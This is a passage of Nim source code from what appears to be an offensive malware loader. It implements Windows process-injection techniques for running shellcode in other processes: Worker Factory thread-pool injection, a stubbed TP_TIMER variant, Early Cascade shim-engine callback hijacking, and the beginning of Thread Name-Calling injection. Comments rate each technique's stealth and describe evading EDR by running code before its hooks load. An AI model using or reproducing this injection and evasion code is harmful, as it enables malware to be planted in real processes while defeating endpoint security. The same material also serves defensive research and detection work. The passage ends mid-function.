                echo &"[!] NtWriteVirtualMemory (stub) failed: 0x{status5:08X}"
              return false
          else:
            if WriteProcessMemory(hProcess, stubAddr, unsafeAddr stubData[0],
                                 stubSize, addr bytesWritten) == 0:
              when defined(VERBOSE):
                echo "[!] WriteProcessMemory (stub) failed"
              return false

          when defined(VERBOSE):
            echo &"[+] Wrote {bytesWritten} bytes of stub"

          # Restore protection to RX
          when USE_INDIRECT_SYSCALLS or USE_DIRECT_SYSCALLS:
            var finalSize = stubSize
            let status6 = NtProtectVirtualMemory(
              hProcess,
              addr stubAddr,
              addr finalSize,
              PAGE_EXECUTE_READ,
              addr oldProtect
            )
            if status6 != 0:
              when defined(VERBOSE):
                echo &"[!] NtProtectVirtualMemory (RX) failed: 0x{status6:08X}"
              return false
          else:
            if VirtualProtectEx(hProcess, stubAddr, stubSize,
                               PAGE_EXECUTE_READ, addr oldProtect) == 0:
              when defined(VERBOSE):
                echo "[!] VirtualProtectEx (RX) failed"
              return false

          when defined(VERBOSE):
            echo "[+] Stub protection restored to RX"

          # Step 8: Inject via TP_WORK (callback points to stub, not shellcode!)
          let success = workerFactoryInject(hProcess, hWorkerFactory, shellcode, stubAddr)

          when defined(VERBOSE):
            if success:
              echo "[+] Worker Factory + Caro-Kann XOR2 injection complete"
              echo &"[*] Stub will Sleep({sleepMs}ms), decrypt, change to RX, execute"
            else:
              echo "[!] Worker Factory injection failed"

          return success

    proc workerFactoryRemote*(shellcode: seq[byte], targetPid: DWORD): bool =
      ## Worker Factory injection without RWX Hunter or Caro-Kann
      ## Allocates new RWX memory and injects shellcode

      when defined(VERBOSE):
        echo &"[*] Worker Factory injection to PID {targetPid}"

      # Open target process
      const desiredAccess = PROCESS_VM_WRITE or PROCESS_VM_OPERATION or
                           PROCESS_QUERY_INFORMATION or PROCESS_VM_READ or
                           PROCESS_CREATE_THREAD or PROCESS_DUP_HANDLE

      var hProcess: HANDLE = 0

      when USE_INDIRECT_SYSCALLS or USE_DIRECT_SYSCALLS:
        var oa: OBJECT_ATTRIBUTES
        oa.Length = cast[ULONG](sizeof(OBJECT_ATTRIBUTES))
        oa.RootDirectory = 0
        oa.ObjectName = nil
        oa.Attributes = 0
        oa.SecurityDescriptor = nil
        oa.SecurityQualityOfService = nil

        var cid: CLIENT_ID
        cid.UniqueProcess = cast[HANDLE](targetPid)
        cid.UniqueThread = 0

        let status = NtOpenProcess(addr hProcess, desiredAccess, addr oa, addr cid)
        if status != 0 or hProcess == 0:
          when defined(VERBOSE):
            echo &"[!] NtOpenProcess failed: 0x{status:08X}"
          return false
      else:
        hProcess = OpenProcess(desiredAccess, FALSE, targetPid)
        if hProcess == 0:
          when defined(VERBOSE):
            echo &"[!] OpenProcess failed: {GetLastError()}"
          return false

      # Allocate RWX memory
      var rwxAddr = VirtualAllocEx(hProcess, nil, shellcode.len.SIZE_T, MEM_COMMIT or MEM_RESERVE, PAGE_EXECUTE_READWRITE)
      if rwxAddr == nil:
        when defined(VERBOSE):
          echo &"[!] VirtualAllocEx failed: {GetLastError()}"
        CloseHandle(hProcess)
        return false

      # Write shellcode
      var bytesWritten: SIZE_T
      if WriteProcessMemory(hProcess, rwxAddr, unsafeAddr shellcode[0], shellcode.len.SIZE_T, addr bytesWritten) == 0:
        when defined(VERBOSE):
          echo &"[!] WriteProcessMemory failed: {GetLastError()}"
        CloseHandle(hProcess)
        return false

      when defined(VERBOSE):
        echo &"[+] Allocated RWX at 0x{cast[uint64](rwxAddr):016X}"
        echo &"[+] Written {bytesWritten} bytes of shellcode"

      # Find WorkerFactory handle
      let hWorkerFactory = findWorkerFactoryHandle(hProcess)
      if hWorkerFactory == 0:
        when defined(VERBOSE):
          echo "[!] Failed to find WorkerFactory handle"
        CloseHandle(hProcess)
        return false

      # Inject via WorkerFactory
      let result = workerFactoryInject(hProcess, hWorkerFactory, shellcode, rwxAddr)

      CloseHandle(hWorkerFactory)
      CloseHandle(hProcess)

      return result

    when USE_RWX_HUNT:
      proc workerFactoryRWXHunter*(shellcode: seq[byte], targetPid: DWORD): bool =
        ## Worker Factory injection with RWX Hunter (no Caro-Kann)
        ## Finds existing RWX memory instead of allocating new

        when defined(VERBOSE):
          echo &"[*] Worker Factory + RWX Hunter injection to PID {targetPid}"

        # Find RWX region
        let (found, rwxAddr, rwxSize, hProcess) = findRWXInProcess(targetPid, shellcode.len.SIZE_T)

        if not found:
          when defined(VERBOSE):
            echo "[!] No RWX region found, falling back to normal allocation"
          return workerFactoryRemote(shellcode, targetPid)

        when defined(VERBOSE):
          echo &"[+] Found RWX region: 0x{cast[uint64](rwxAddr):016X} ({rwxSize} bytes)"

        # Write shellcode to found RWX region
        var bytesWritten: SIZE_T
        if WriteProcessMemory(hProcess, rwxAddr, unsafeAddr shellcode[0], shellcode.len.SIZE_T, addr bytesWritten) == 0:
          when defined(VERBOSE):
            echo &"[!] WriteProcessMemory failed: {GetLastError()}"
          CloseHandle(hProcess)
          return false

        # Find WorkerFactory handle
        let hWorkerFactory = findWorkerFactoryHandle(hProcess)
        if hWorkerFactory == 0:
          when defined(VERBOSE):
            echo "[!] Failed to find WorkerFactory handle"
          CloseHandle(hProcess)
          return false

        # Inject via WorkerFactory
        let result = workerFactoryInject(hProcess, hWorkerFactory, shellcode, rwxAddr)

        CloseHandle(hWorkerFactory)
        CloseHandle(hProcess)

        return result


#═══════════════════════════════════════════════════════════════
# TP_TIMER INJECTION - STEALTH 9/10
#═══════════════════════════════════════════════════════════════
# Thread pool timer-based callback execution
#
# How it works:
#  1. Find IRTimer handle in target process
#  2. Find WorkerFactory handle for thread pool information
#  3. Create TP_TIMER object with shellcode as callback
#  4. Modify timer structure to associate with target's thread pool
#  5. Use NtSetTimer2 to trigger timer and execute shellcode
#
# Stealth advantages:
#  - Timers are common in legitimate applications
#  - No new thread creation (uses thread pool workers)
#  - Standard Windows API (CreateThreadpoolTimer)
#  - More legitimate than TP_WAIT (no IoCompletion hijacking)
#  - Works with RWX Hunter and Caro-Kann
#═══════════════════════════════════════════════════════════════

when defined(LOADER):
  when USE_TP_TIMER:
    # Note: This implementation requires many of the same structures as Worker Factory
    # We reuse handle finding logic from workerfactory.nim

    #═══════════════════════════════════════════════════════════════
    # TP_TIMER Structures and Types
    #═══════════════════════════════════════════════════════════════

    # Timer parameters structure
    type
      T2_SET_PARAMETERS* {.pure.} = object
        Version*: ULONG
        Reserved*: ULONG
        NoWakeTolerance*: LONGLONG
      PT2_SET_PARAMETERS* = ptr T2_SET_PARAMETERS

    # Simplified TP_TIMER structure (full version is extremely complex)
    # This is a minimal working version - can be expanded for more advanced usage
    const
      TIMER_ALL_ACCESS* = 0x1F0003

    # CRT functions for handle finding
    proc wcsncmp(string1, string2: pointer, count: int): int {.stdcall, importc:"wcsncmp", header:"<string.h>".}
    proc wcslen(string1: pointer): int {.stdcall, importc:"wcslen", header:"<string.h>".}

    # Object information class constants for NtQueryObject
    const
      ObjectBasicInformation: ULONG = 0
      ObjectNameInformation: ULONG = 1
      ObjectTypeInformation: ULONG = 2

    #═══════════════════════════════════════════════════════════════
    # Timer Handle Finding
    #═══════════════════════════════════════════════════════════════

    proc findIRTimerHandle*(hProcess: HANDLE): HANDLE =
      ## Find IRTimer handle in target process
      ## IRTimer is the internal Windows timer queue object used by thread pools

      when defined(VERBOSE):
        echo "[*] Searching for IRTimer handle in target process..."

      var
        pProcessSnapshotInfo: PPROCESS_HANDLE_SNAPSHOT_INFORMATION
        objectInfo: PPUBLIC_OBJECT_TYPE_INFORMATION
        objectTypeReturnLen: ULONG
        totalHandles: DWORD
        handleInfoSize: SIZE_T
        status: NTSTATUS
        duplicatedHandle: HANDLE = 0
        targetTypeName = newWideCString("IRTimer")

      # Get total handle count
      if GetProcessHandleCount(hProcess, addr totalHandles) == 0:
        when defined(VERBOSE):
          echo &"[!] GetProcessHandleCount failed: {GetLastError()}"
        return 0

      # Allocate buffer for handle snapshot
      handleInfoSize = sizeof(PROCESS_HANDLE_SNAPSHOT_INFORMATION) +
                       ((totalHandles.int + 15) * sizeof(PROCESS_HANDLE_TABLE_ENTRY_INFO))

      pProcessSnapshotInfo = cast[PPROCESS_HANDLE_SNAPSHOT_INFORMATION](
        HeapAlloc(GetProcessHeap(), HEAP_ZERO_MEMORY, handleInfoSize)
      )
      if pProcessSnapshotInfo == nil:
        return 0

      # Query process handles
      when USE_INDIRECT_SYSCALLS or USE_DIRECT_SYSCALLS:
        status = NtQueryInformationProcess(
          hProcess,
          cast[PROCESSINFOCLASS](51),
          cast[PVOID](pProcessSnapshotInfo),
          handleInfoSize.ULONG,
          nil
        )
      else:
        when defined(iatHashing):
          let pNtQueryInformationProcess = cast[proc(
            ProcessHandle: HANDLE,
            ProcessInformationClass: PROCESSINFOCLASS,
            ProcessInformation: PVOID,
            ProcessInformationLength: ULONG,
            ReturnLength: PULONG
          ): NTSTATUS {.stdcall.}](getNtQueryInformationProcess())
        else:
          let pNtQueryInformationProcess = cast[proc(
            ProcessHandle: HANDLE,
            ProcessInformationClass: PROCESSINFOCLASS,
            ProcessInformation: PVOID,
            ProcessInformationLength: ULONG,
            ReturnLength: PULONG
          ): NTSTATUS {.stdcall.}](GetProcAddress(GetModuleHandleA("ntdll.dll"), "NtQueryInformationProcess"))

        status = pNtQueryInformationProcess(
          hProcess,
          cast[PROCESSINFOCLASS](51),
          cast[PVOID](pProcessSnapshotInfo),
          handleInfoSize.ULONG,
          nil
        )

      if status != 0:
        HeapFree(GetProcessHeap(), 0, pProcessSnapshotInfo)
        return 0

      # Iterate through handles to find IRTimer
      var pProcSnapHandles = cast[ptr UncheckedArray[PROCESS_HANDLE_TABLE_ENTRY_INFO]](addr pProcessSnapshotInfo.Handles)

      for i in 0 ..< pProcessSnapshotInfo.NumberOfHandles:
        if DuplicateHandle(
          hProcess,
          pProcSnapHandles[i].HandleValue,
          GetCurrentProcess(),
          addr duplicatedHandle,
          TIMER_ALL_ACCESS,
          FALSE,
          0
        ) == 0:
          continue

        # Query object type
        when USE_INDIRECT_SYSCALLS or USE_DIRECT_SYSCALLS:
          status = NtQueryObject(
            duplicatedHandle,
            ObjectTypeInformation,
            nil,
            0,
            addr objectTypeReturnLen
          )
        else:
          let pNtQueryObject = cast[proc(
            Handle: HANDLE,
            ObjectInformationClass: OBJECT_INFORMATION_CLASS,
            ObjectInformation: PVOID,
            ObjectInformationLength: ULONG,
            ReturnLength: PULONG
          ): NTSTATUS {.stdcall.}](GetProcAddress(GetModuleHandleA("ntdll.dll"), "NtQueryObject"))

          status = pNtQueryObject(
            duplicatedHandle,
            ObjectTypeInformation,
            nil,
            0,
            addr objectTypeReturnLen
          )

        if status != STATUS_INFO_LENGTH_MISMATCH:
          CloseHandle(duplicatedHandle)
          continue

        objectInfo = cast[PPUBLIC_OBJECT_TYPE_INFORMATION](
          HeapAlloc(GetProcessHeap(), HEAP_ZERO_MEMORY, objectTypeReturnLen)
        )
        if objectInfo == nil:
          CloseHandle(duplicatedHandle)
          continue

        # Query again with buffer
        when USE_INDIRECT_SYSCALLS or USE_DIRECT_SYSCALLS:
          status = NtQueryObject(
            duplicatedHandle,
            ObjectTypeInformation,
            cast[PVOID](objectInfo),
            objectTypeReturnLen,
            nil
          )
        else:
          let pNtQueryObject = cast[proc(
            Handle: HANDLE,
            ObjectInformationClass: OBJECT_INFORMATION_CLASS,
            ObjectInformation: PVOID,
            ObjectInformationLength: ULONG,
            ReturnLength: PULONG
          ): NTSTATUS {.stdcall.}](GetProcAddress(GetModuleHandleA("ntdll.dll"), "NtQueryObject"))

          status = pNtQueryObject(
            duplicatedHandle,
            ObjectTypeInformation,
            cast[PVOID](objectInfo),
            objectTypeReturnLen,
            nil
          )

        if status == 0:
          # Check if this is IRTimer
          let targetPtr = unsafeAddr(targetTypeName[0])
          let bufferPtr = cast[pointer](objectInfo.TypeName.Buffer)
          if wcsncmp(targetPtr, bufferPtr, wcslen(targetPtr)) == 0:
            when defined(VERBOSE):
              echo &"[+] Found IRTimer handle: 0x{cast[uint64](duplicatedHandle):X}"
            HeapFree(GetProcessHeap(), 0, objectInfo)
            HeapFree(GetProcessHeap(), 0, pProcessSnapshotInfo)
            return duplicatedHandle

        HeapFree(GetProcessHeap(), 0, objectInfo)
        CloseHandle(duplicatedHandle)

      HeapFree(GetProcessHeap(), 0, pProcessSnapshotInfo)
      when defined(VERBOSE):
        echo "[!] IRTimer handle not found"
      return 0

    #═══════════════════════════════════════════════════════════════
    # TP_TIMER Injection (Simplified Implementation)
    #═══════════════════════════════════════════════════════════════

    proc tpTimerInject*(hProcess: HANDLE, hTimer: HANDLE, shellcode: seq[byte], rwxAddr: PVOID): bool =
      ## Core TP_TIMER injection - simplified version
      ## Note: Full implementation requires complex thread pool structure manipulation
      ## This version provides basic timer-based execution

      when defined(VERBOSE):
        echo "[*] Setting up TP_TIMER injection..."

      # For now, this is a simplified placeholder
      # Full implementation would require extensive FULL_TP_TIMER structure manipulation
      # Similar to the complex logic in resources/Injections/timer_tptimer.nim lines 625-713

      when defined(VERBOSE):
        echo "[!] TP_TIMER injection requires complex thread pool structure manipulation"
        echo "[!] This is a simplified implementation - full version pending"
        echo "[!] Consider using Worker Factory (9.7/10 stealth) instead"

      # Return false for now - this needs full implementation
      return false

    #═══════════════════════════════════════════════════════════════
    # Main TP_TIMER Entry Points (Stubs for now)
    #═══════════════════════════════════════════════════════════════

    proc tpTimerRemote*(shellcode: seq[byte], targetPid: DWORD): bool =
      ## TP_TIMER injection without RWX Hunter or Caro-Kann
      ## NOTE: Simplified stub - full implementation pending

      when defined(VERBOSE):
        echo "[!] TP_TIMER injection not fully implemented yet"
        echo "[!] Please use Worker Factory (--worker-factory) for maximum stealth (9.7/10)"
        echo "[!] Or use Pool Party TP_WAIT (--pool-party-wait) for 8/10 stealth"

      return false

    when USE_RWX_HUNT:
      proc tpTimerRWXHunter*(shellcode: seq[byte], targetPid: DWORD): bool =
        ## TP_TIMER injection with RWX Hunter
        ## NOTE: Simplified stub - full implementation pending

        when defined(VERBOSE):
          echo "[!] TP_TIMER + RWX Hunter not fully implemented yet"

        return false

    when USE_CARO_KANN:
      proc tpTimerCaroKann*(shellcode: seq[byte], targetPid: DWORD): bool =
        ## TP_TIMER injection with Caro-Kann
        ## NOTE: Simplified stub - full implementation pending

        when defined(VERBOSE):
          echo "[!] TP_TIMER + Caro-Kann not fully implemented yet"

        return false

      when USE_RWX_HUNT:
        proc tpTimerCaroKannRWXHunter*(shellcode: seq[byte], targetPid: DWORD): bool =
          ## TP_TIMER + Caro-Kann + RWX Hunter
          ## NOTE: Simplified stub - full implementation pending

          when defined(VERBOSE):
            echo "[!] TP_TIMER + Caro-Kann + RWX Hunter not fully implemented yet"

          return false


#═══════════════════════════════════════════════════════════════
# EARLY CASCADE INJECTION - Shim Engine Callback Hijack
#═══════════════════════════════════════════════════════════════
# Hijacks the Windows Shim Engine callback (g_pfnSE_DllLoaded)
# to execute shellcode BEFORE EDR DLLs load during process
# initialization. Shellcode runs during the DLL loading phase,
# before any EDR hooks are installed.
#
# How it works:
#  1. Spawn target process suspended with CFG disabled
#  2. Allocate memory in remote process for stub + shellcode
#  3. Scan ntdll to resolve g_pfnSE_DllLoaded and g_ShimsEnabled
#  4. Patch cascade stub with payload address, g_ShimsEnabled,
#     NtQueueApcThread, and context pointers
#  5. Write stub + shellcode to remote process
#  6. Enable shim engine (g_ShimsEnabled = 1) in remote process
#  7. Encode stub address and write to g_pfnSE_DllLoaded
#  8. Resume thread — shellcode executes before EDR DLL loads
#
# Important implementation notes:
#  - Child process MUST be spawned with CFG disabled (mitigation policy)
#    otherwise the shim engine callback dispatch triggers CFG violation
#  - Pointer encoding uses SharedUserData cookie (0x7FFE0330), NOT the
#    per-process cookie. Read as uint32 to avoid sign-extension.
#  - No CreateRemoteThread — uses APC via shim engine callback
#═══════════════════════════════════════════════════════════════

when defined(LOADER):
  when USE_EARLY_CASCADE:
    import std/bitops

    # 66-byte x64 stub that queues an APC to execute the payload
    # Offsets: 16=payload_addr, 25=g_ShimsEnabled, 35=context, 49=NtQueueApcThread
    var cascade_stub_x64 = [
        byte 0x48, 0x83, 0xec, 0x38,                     # sub rsp, 38h
        0x33, 0xc0,                                       # xor eax, eax
        0x45, 0x33, 0xc9,                                 # xor r9d, r9d
        0x48, 0x21, 0x44, 0x24, 0x20,                     # and [rsp+38h+var_18], rax
        0x48, 0xba,                                       #
        0x88, 0x88, 0x88, 0x88, 0x88, 0x88, 0x88, 0x88,  # mov rdx, 8888888888888888h (payload addr)
        0xa2,                                             # (offset: 25)
        0x99, 0x99, 0x99, 0x99, 0x99, 0x99, 0x99, 0x99,  # mov ds:9999999999999999h, al (g_ShimsEnabled)
        0x49, 0xb8,                                       #
        0x77, 0x77, 0x77, 0x77, 0x77, 0x77, 0x77, 0x77,  # mov r8, 7777777777777777h (context)
        0x48, 0x8d, 0x48, 0xfe,                           # lea rcx, [rax-2]
        0x48, 0xb8,                                       #
        0x66, 0x66, 0x66, 0x66, 0x66, 0x66, 0x66, 0x66,  # mov rax, 6666666666666666h (NtQueueApcThread)
        0xff, 0xd0,                                       # call rax
        0x33, 0xc0,                                       # xor eax, eax
        0x48, 0x83, 0xc4, 0x38,                           # add rsp, 38h
        0xc3                                              # retn
    ]

    proc resolveShimPointers(): (pointer, pointer) =
      ## Scan ntdll from RtlQueryDepthSList for g_pfnSE_DllLoaded and g_ShimsEnabled
      ## ntdll is mapped at the same address across processes, so local scan is valid
      var
        g_ShimsEnabled, g_pfnSE_DllLoaded: pointer
        tmp: pointer
        i: int
        offset: uint

      tmp = GetProcAddress(GetModuleHandleA("ntdll.dll"), "RtlQueryDepthSList")

      # Scan until end of LdrpInitShimEngine (two 0xccc3 function boundaries)
      while (i != 2):
        if cast[ptr uint16](tmp)[] == 0xccc3:
          i += 1
        tmp = cast[pointer](cast[uint](tmp) + 1)

      # Scan until 0x488b3d: mov rdi, qword [rel g_pfnSE_DllLoaded]
      while ((cast[ptr uint32](tmp)[] and 0xFFFFFF) != 0x3d8b48):
        tmp = cast[pointer](cast[uint](tmp) + 1)

      # g_pfnSE_DllLoaded offset (RIP-relative)
      offset = cast[ptr uint32](cast[uint](tmp) + 3)[]
      g_pfnSE_DllLoaded = cast[pointer](cast[uint](tmp) + offset + 7)

      # Scan until 0x443825: cmp byte [rel g_ShimsEnabled], r12b
      while ((cast[ptr uint32](tmp)[] and 0xFFFFFF) != 0x253844):
        tmp = cast[pointer](cast[uint](tmp) + 1)

      # g_ShimsEnabled offset (RIP-relative)
      offset = cast[ptr uint32](cast[uint](tmp) + 3)[]
      g_ShimsEnabled = cast[pointer](cast[uint](tmp) + offset + 7)

      return (g_pfnSE_DllLoaded, g_ShimsEnabled)

    proc sysEncodeFnPointer(fnPointer: uint): pointer =
      ## Encode function pointer using SharedUserData cookie (EncodeSystemPointer)
      ## Cookie at 0x7ffe0330 (KUSER_SHARED_DATA.Cookie)
      ## IMPORTANT: Read as uint32 to avoid sign-extension when converting to uint64.
      ## winim's ULONG is int32 — if bit 31 is set, .uint sign-extends to 64 bits, corrupting the XOR.
      let cookie32 = cast[ptr uint32](0x7ffe0330)[]
      let cookie64 = cookie32.uint  # Zero-extends uint32 → uint64
      let rotateAmount = cast[int](cookie32 and 0x3f)
      return cast[pointer]((cookie64 xor fnPointer).rotateRightBits(rotateAmount))

    proc cascadeInject(hProcess: HANDLE, hThread: HANDLE, shellcode: openArray[byte]): bool =
      ## Main Early Cascade injection orchestration
      ## Receives process/thread handles from execution.nim (reuses PPID spoofing/BNDM)
      var
        memory: pointer
        g_Value: pointer
        length: int
        offset: int

      length = sizeof(cascade_stub_x64) + shellcode.len

      # Step 1: Allocate remote memory for stub + payload
      when USE_DIRECT_SYSCALLS or USE_INDIRECT_SYSCALLS or USE_HWBP_SYSCALLS:
        var baseAddr: PVOID = nil
        var regionSize: SIZE_T = cast[SIZE_T](length)

        let status = NtAllocateVirtualMemory(
          hProcess,
          addr baseAddr,
          0,
          addr regionSize,
          MEM_COMMIT or MEM_RESERVE,
          PAGE_EXECUTE_READWRITE
        )
        if status != 0:
          when defined(VERBOSE):
            echo &"[!] NtAllocateVirtualMemory failed: {status:#x}"
          return false

        memory = baseAddr
        when defined(VERBOSE):
          echo &"[+] NtAllocateVirtualMemory: {cast[uint](memory).toHex} ({length} bytes)"
      else:
        memory = VirtualAllocEx(
          hProcess, nil, length, MEM_RESERVE or MEM_COMMIT, PAGE_EXECUTE_READWRITE
        )
        if memory == nil:
          when defined(VERBOSE):
            echo &"[!] VirtualAllocEx failed: {GetLastError().toHex}"
          return false

        when defined(VERBOSE):
          echo &"[+] VirtualAllocEx: {cast[uint](memory).toHex} ({length} bytes)"

      # Step 2: Resolve g_pfnSE_DllLoaded and g_ShimsEnabled locally
      var (g_pfnSE_DllLoaded, g_ShimsEnabled) = resolveShimPointers()
      when defined(VERBOSE):
        echo &"[i] g_ShimsEnabled:    {cast[uint](g_ShimsEnabled).toHex}"
        echo &"[i] g_pfnSE_DllLoaded: {cast[uint](g_pfnSE_DllLoaded).toHex}"

      # Step 3: Patch stub offsets
      # Offset 16: payload address (stub + sizeof stub = where payload will be written)
      g_Value = cast[pointer](cast[uint](memory) + sizeof(cascade_stub_x64).uint)
      copyMem(cascade_stub_x64[16].addr, g_Value.addr, sizeof(pointer))

      # Offset 25: g_ShimsEnabled address (to reset after callback fires)
      copyMem(cascade_stub_x64[25].addr, g_ShimsEnabled.addr, sizeof(pointer))

      # Offset 35: context pointer (nil for shellcode-only injection)
      g_Value = nil
      copyMem(cascade_stub_x64[35].addr, g_Value.addr, sizeof(pointer))

      # Offset 49: NtQueueApcThread address
      g_Value = cast[pointer](GetProcAddress(GetModuleHandle("ntdll.dll"), "NtQueueApcThread"))
      copyMem(cascade_stub_x64[49].addr, g_Value.addr, sizeof(pointer))

      # Step 4: Write stub to remote process
      when USE_DIRECT_SYSCALLS or USE_INDIRECT_SYSCALLS or USE_HWBP_SYSCALLS:
        var bytesWritten: SIZE_T
        var writeStatus = NtWriteVirtualMemory(
          hProcess,
          cast[PVOID](cast[uint](memory) + offset.uint),
          cascade_stub_x64[0].addr,
          cast[SIZE_T](sizeof(cascade_stub_x64)),
          addr bytesWritten
        )
        if writeStatus != 0:
          when defined(VERBOSE):
            echo &"[!] NtWriteVirtualMemory (stub) failed: {writeStatus:#x}"
          return false
      else:
        if WriteProcessMemory(
          hProcess,
          cast[LPVOID](cast[uint](memory) + offset.uint),
          cascade_stub_x64[0].addr,
          sizeof(cascade_stub_x64),
          nil,
        ) == 0:
          when defined(VERBOSE):
            echo &"[!] WriteProcessMemory (stub) failed: {GetLastError().toHex}"
          return false

      # Step 5: Write payload after stub
      offset += sizeof(cascade_stub_x64)
      when USE_DIRECT_SYSCALLS or USE_INDIRECT_SYSCALLS or USE_HWBP_SYSCALLS:
        var payloadBytesWritten: SIZE_T
        writeStatus = NtWriteVirtualMemory(
          hProcess,
          cast[PVOID](cast[uint](memory) + offset.uint),
          unsafeAddr shellcode[0],
          cast[SIZE_T](shellcode.len),
          addr payloadBytesWritten
        )
        if writeStatus != 0:
          when defined(VERBOSE):
            echo &"[!] NtWriteVirtualMemory (payload) failed: {writeStatus:#x}"
          return false
      else:
        if WriteProcessMemory(
          hProcess,
          cast[LPVOID](cast[uint](memory) + offset.uint),
          unsafeAddr shellcode[0],
          shellcode.len,
          nil,
        ) == 0:
          when defined(VERBOSE):
            echo &"[!] WriteProcessMemory (payload) failed: {GetLastError().toHex}"
          return false

      when defined(VERBOSE):
        echo &"[+] Wrote stub + payload ({length} bytes) to remote process"

      # Step 6: Enable shim engine in remote process (g_ShimsEnabled = 1)
      var shimEnabled: byte = 1
      when USE_DIRECT_SYSCALLS or USE_INDIRECT_SYSCALLS or USE_HWBP_SYSCALLS:
        var shimBytesWritten: SIZE_T
        writeStatus = NtWriteVirtualMemory(
          hProcess,
          g_ShimsEnabled,
          addr shimEnabled,
          cast[SIZE_T](sizeof(byte)),
          addr shimBytesWritten
        )
        if writeStatus != 0:
          when defined(VERBOSE):
            echo &"[!] NtWriteVirtualMemory (g_ShimsEnabled) failed: {writeStatus:#x}"
          return false
      else:
        if WriteProcessMemory(
          hProcess, g_ShimsEnabled, addr shimEnabled, sizeof(byte), nil
        ) == 0:
          when defined(VERBOSE):
            echo &"[!] WriteProcessMemory (g_ShimsEnabled) failed: {GetLastError().toHex}"
          return false

      # Step 7: Change protection on g_pfnSE_DllLoaded (.mrdata section is read-only after init)
      var oldProtect: DWORD
      discard VirtualProtectEx(hProcess, g_pfnSE_DllLoaded, sizeof(PVOID), PAGE_READWRITE, addr oldProtect)

      # Step 8: Encode stub address and write to g_pfnSE_DllLoaded
      g_Value = sysEncodeFnPointer(cast[uint](memory))

      when USE_DIRECT_SYSCALLS or USE_INDIRECT_SYSCALLS or USE_HWBP_SYSCALLS:
        var callbackBytesWritten: SIZE_T
        writeStatus = NtWriteVirtualMemory(
          hProcess,
          g_pfnSE_DllLoaded,
          g_Value.addr,
          cast[SIZE_T](sizeof(PVOID)),
          addr callbackBytesWritten
        )
        if writeStatus != 0:
          when defined(VERBOSE):
            echo &"[!] NtWriteVirtualMemory (g_pfnSE_DllLoaded) failed: {writeStatus:#x}"
          return false
      else:
        if WriteProcessMemory(
          hProcess, g_pfnSE_DllLoaded, g_Value.addr, sizeof(PVOID), nil
        ) == 0:
          when defined(VERBOSE):
            echo &"[!] WriteProcessMemory (g_pfnSE_DllLoaded) failed: {GetLastError().toHex}"
          return false

      # Restore original protection
      var dummy: DWORD
      discard VirtualProtectEx(hProcess, g_pfnSE_DllLoaded, sizeof(PVOID), oldProtect, addr dummy)

      # Step 9: Resume thread — shim engine callback fires before EDR loads
      when USE_DIRECT_SYSCALLS or USE_INDIRECT_SYSCALLS or USE_HWBP_SYSCALLS:
        let resumeStatus = NtResumeThread(hThread, nil)
        if resumeStatus != 0:
          when defined(VERBOSE):
            echo &"[!] NtResumeThread failed: {resumeStatus:#x}"
          return false
      else:
        if ResumeThread(hThread) == cast[DWORD](-1):
          when defined(VERBOSE):
            echo &"[!] ResumeThread failed: {GetLastError().toHex}"
          return false

      when defined(VERBOSE):
        echo "[+] Early Cascade injection complete — shellcode executes before EDR DLLs load"

      return true


#═══════════════════════════════════════════════════════════════
# THREAD NAME-CALLING INJECTION (hasherezade / Check Point Research)
#═══════════════════════════════════════════════════════════════
# Abuses GetThreadDescription/SetThreadDescription APIs to inject
# shellcode into a remote process without VirtualAllocEx or
# WriteProcessMemory.
#
# How it works:
#  1. Spawn target process suspended, then resume + wait for init
#  2. NtSetInformationThread(ThreadNameInformation=38) — kernel
#     stores shellcode as "thread name" in non-paged pool
#  3. Queue APC: GetThreadDescription(NtCurrentThread, &PEB+0x340)
#     — remote process allocates heap buffer, copies shellcode
#     from kernel pool into its own user-mode memory, writes
#     pointer to PEB.SpareUlongs
#  4. Poll PEB+0x340 via ReadProcessMemory for the buffer pointer
#  5. VirtualProtectEx → change buffer from RW to RX
#  6. Queue APC: RtlDispatchAPC(shellcodePtr, 0, -1) — executes
#
# Why this is stealthy:
#  - No VirtualAllocEx / WriteProcessMemory / NtWriteVirtualMemory
#  - Remote allocation done by GetThreadDescription (heap alloc)
#  - Write primitive is NtSetInformationThread (thread naming API)
#  - Execution via RtlDispatchAPC (undocumented, ordinal-only)
#  - NtQueueApcThreadEx2 Special User APCs fire on any thread
#  - Very few EDRs monitor ThreadNameInformation for injection
#
# Requires: Windows 10 build 19045+ (for NtQueueApcThreadEx2)
# Reference: https://research.checkpoint.com/2024/thread-name-calling/
#            https://github.com/hasherezade/thread_namecalling
#═══════════════════════════════════════════════════════════════

when defined(LOADER):
  when USE_THREAD_NAME_CALLING:

    const
      TncThreadNameInformation = 38'u32
      TncSpecialUserApc = 1'u32  # QUEUE_USER_APC_FLAGS_SPECIAL_USER_APC
      TncPebSpareOffset = 0x340'u64  # PEB.SpareUlongs — unused field

    type
      TncUnicodeStr = object
        Length: uint16
        MaximumLength: uint16
        Buffer: pointer

      # PROCESS_BASIC_INFORMATION for PEB address retrieval
      TncProcessBasicInfo = object
        ExitStatus: int32
        PebBaseAddress: pointer
        AffinityMask: uint
        BasePriority: int32
        UniqueProcessId: uint
        InheritedFromUniqueProcessId: uint

      # NtQueueApcThreadEx2 — Special User APCs (Win10 19045+)
      TncQueueApcEx2Proc = proc(
        ThreadHandle: HANDLE,
        ReserveHandle: HANDLE,
        ApcFlags: ULONG,
        ApcRoutine: PVOID,
        ApcArgument1: PVOID,
        ApcArgument2: PVOID,
        ApcArgument3: PVOID
      ): NTSTATUS {.stdcall.}

      # NtQueryInformationProcess for PEB address
      TncQueryProcessProc = proc(
        ProcessHandle: HANDLE,
        ProcessInformationClass: ULONG,
        ProcessInformation: PVOID,
        ProcessInformationLength: ULONG,
        ReturnLength: ptr ULONG
      ): NTSTATUS {.stdcall.}

    proc threadNameCallingInject(hProcess: HANDLE, hThread: HANDLE, shellcode: openArray[byte]): bool =
      ## Thread Name-Calling injection — two-APC approach
      ## 1) Resume suspended process so kernelbase.dll initializes
      ## 2) NtSetInformationThread writes shellcode to kernel pool as thread name
      ## 3) GetThreadDescription APC copies to remote heap
      ## 4) RtlDispatchAPC APC executes it

      let hNtdll = GetModuleHandleA("ntdll.dll")
      let hKernelbase = GetModuleHandleA("kernelbase.dll")

      # === Resolve required APIs ===

      let pQueueApcEx2 = cast[TncQueueApcEx2Proc](GetProcAddress(hNtdll, "NtQueueApcThreadEx2"))
      if pQueueApcEx2 == nil:
        when defined(VERBOSE):
          echo "[!] NtQueueApcThreadEx2 not found (requires Win10 build 19045+)"
        return false

      let pGetThreadDesc = cast[PVOID](GetProcAddress(hKernelbase, "GetThreadDescription"))
